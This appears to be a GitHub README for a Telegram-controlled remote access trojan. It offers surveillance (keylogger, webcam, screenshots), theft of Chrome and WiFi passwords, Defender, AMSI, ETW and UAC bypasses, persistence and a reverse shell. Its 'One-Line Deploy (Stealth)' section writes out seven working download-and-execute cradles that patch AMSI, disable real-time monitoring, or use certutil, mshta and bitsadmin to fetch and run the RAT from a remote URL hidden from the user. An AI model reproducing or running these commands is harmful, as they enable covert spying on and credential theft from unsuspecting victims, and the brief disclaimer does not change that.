# 🛡️ Nexus Telegram C2 RAT v2.0

> Telegram Bot powered C2 RAT — Control from anywhere in the world. No VPS needed.

> **For authorized penetration testing and security research only.**

---

## 🔥 Features

| Feature | Description |
|---------|-------------|
| **📱 Telegram C2** | Control via Telegram bot from anywhere |
| **🔒 AES Encryption** | All communications encrypted |
| **🛡️ Defender Bypass** | Disable Windows Defender, AMSI, ETW |
| **📌 Persistence** | Startup, Registry, Scheduled Task |
| **⌨️ Keylogger** | Real-time keystroke capture |
| **📸 Screenshot** | Capture screen, send to Telegram |
| **📷 Webcam** | Capture webcam, send to Telegram |
| **🔑 Credentials** | Chrome passwords, WiFi passwords |
| **📁 File Operations** | Upload, download, read, write, delete |
| **⚙️ Process Control** | List, kill processes |
| **🌐 Network** | Port scan, reverse shell |
| **😂 Prank** | Lock screen, BSOD, message boxes |
| **💣 Self-Destruct** | Delete all traces |

---

## ⚡ One-Line Deploy (Stealth)

### PowerShell — AMSI Memory Patch (Bypass Script Scanning)
```powershell
[Ref].Assembly.GetTypes()|?{$_.Name -like '*iUtils'}|%{$b=$b};$d=$b.GetFields('NonPublic,Static');$d|?{$_.Name -like '*Context'}|%{$f=$f};$g=$f.GetValue($null);[IntPtr]$ptr=$g;[UInt32[]]$buf=@(0);[System.Runtime.InteropServices.Marshal]::Copy($buf,0,$ptr,1);iex(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py')
```

### PowerShell — AmsiInitFailed Hook (One-liner)
```powershell
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true);iex(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py')
```

### PowerShell — .NET Reflection (No PowerShell traces)
```powershell
$a=[Reflection.Assembly]::LoadWithPartialName('System.Net');$c=New-Object System.Net.WebClient;$c.Headers['User-Agent']='Mozilla/5.0';$code=$c.DownloadString('https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py');[ScriptBlock]::Create($code).Invoke()
```

### PowerShell — Full Defender + AMSI + ETW Bypass
```powershell
Start-Process powershell -ArgumentList "-ep bypass -w hidden -c `[Ref].Assembly.GetTypes()`|?`{`$_.Name -like '*iUtils'`}`|`%`{`$c=`$b`}`;`$d=`$c.GetFields('NonPublic,Static')`|`?`{`$_.Name -like '*Context'`}`|`%`{`$f=`$e`}`;`$g=`$f.GetValue(`$null)`;[IntPtr]`$ptr=`$g`;[UInt32[]]`$buf=@(0)`;[System.Runtime.InteropServices.Marshal]::Copy(`$buf,0,`$ptr,1)`;Set-MpPreference -DisableRealtimeMonitoring `$true` 2>&1|Out-Null`;$x=New-Object Net.WebClient`;$x.Headers['User-Agent']='Mozilla/5.0'`;$c=$x.DownloadString('https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py')`;IEX `$c`" -WindowStyle Hidden
```

### CertUtil — No PowerShell (LOLBin)
```cmd
certutil -urlcache -split -f https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py %TEMP%\update.pyw & start /min pythonw %TEMP%\update.pyw
```

### MSHTA — No PowerShell (Living off the Land)
```cmd
mshta vbscript:Execute("CreateObject(""WScript.Shell"").Run ""powershell -ep bypass -w hidden -c IEX(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py')"",0,False:close")
```

### BitsAdmin — Silent Download (No PowerShell)
```cmd
bitsadmin /transfer job /download /priority high https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py %TEMP%\update.pyw & start /min pythonw %TEMP%\update.pyw
```

---

## 🚀 Quick Start

### 1. Install Dependencies
```bash
pip install requests pillow opencv-python pynput
```

### 2. Run
```bash
python3 telegram_rat.py
```

### 3. Control from Telegram
1. Open your bot in Telegram
2. Send `/start`
3. See the connection beacon
4. Send commands — results come back in chat!

---

## 📋 Commands

### 🖥️ System
| Command | Description |
|---------|-------------|
| `sysinfo` | Full system info |
| `whoami` | Current user |
| `id` | User/group ID |
| `ip` | Local IP |
| `admin` | Check admin status |

### ⚡ Shell
| Command | Description |
|---------|-------------|
| `shell <cmd>` | Execute shell command |
| `cmd <cmd>` | Execute Windows cmd |
| `powershell <cmd>` | Execute PowerShell |
| `ps` | List processes |
| `kill <pid>` | Kill process |

### 📁 Files
| Command | Description |
|---------|-------------|
| `ls [path]` | List files |
| `cd <path>` | Change directory |
| `pwd` | Current directory |
| `cat <file>` | Read file |
| `write path\|content` | Write file |
| `download <file>` | Send file to Telegram |
| `rm <file>` | Delete file |
| `mkdir <dir>` | Create directory |

### 🛡️ Security
| Command | Description |
|---------|-------------|
| `defender` | Disable Windows Defender |
| `defender_exclusions` | Add exclusions |
| `amsi` | Bypass AMSI |
| `etw` | Bypass ETW |
| `uac` | Bypass UAC |
| `disable_firewall` | Disable firewall |

### 📌 Persistence
| Command | Description |
|---------|-------------|
| `persist` | Install persistence |
| `unpersist` | Remove persistence |

### 📸 Surveillance
| Command | Description |
|---------|-------------|
| `screenshot` / `ss` | Capture screen |
| `webcam` | Capture webcam |
| `keylog_start` | Start keylogger |
| `keylog_dump` | Get captured keys |
| `keylog_stop` | Stop keylogger |

### 🔑 Credentials
| Command | Description |
|---------|-------------|
| `wifi_creds` | Get WiFi passwords |
| `chrome_creds` | Get Chrome passwords |
| `clipboard` | Get clipboard |

### 🌐 Network
| Command | Description |
|---------|-------------|
| `network` | Network config |
| `scanports <ip>` | Port scan |
| `reverse_shell <ip:port>` | Reverse shell |

### 😂 Prank
| Command | Description |
|---------|-------------|
| `lock` | Lock screen |
| `msg <text>` | Message box |
| `bsod` | Fake BSOD |

### 🔧 Misc
| Command | Description |
|---------|-------------|
| `hash <text>` | MD5 + SHA256 |
| `python <expr>` | Evaluate Python |
| `self_destruct` | Delete everything |
| `help` | Show all commands |

---

## ⚠️ Disclaimer

For educational and authorized security testing only. Unauthorized use is illegal.

---

## 📜 License

MIT License
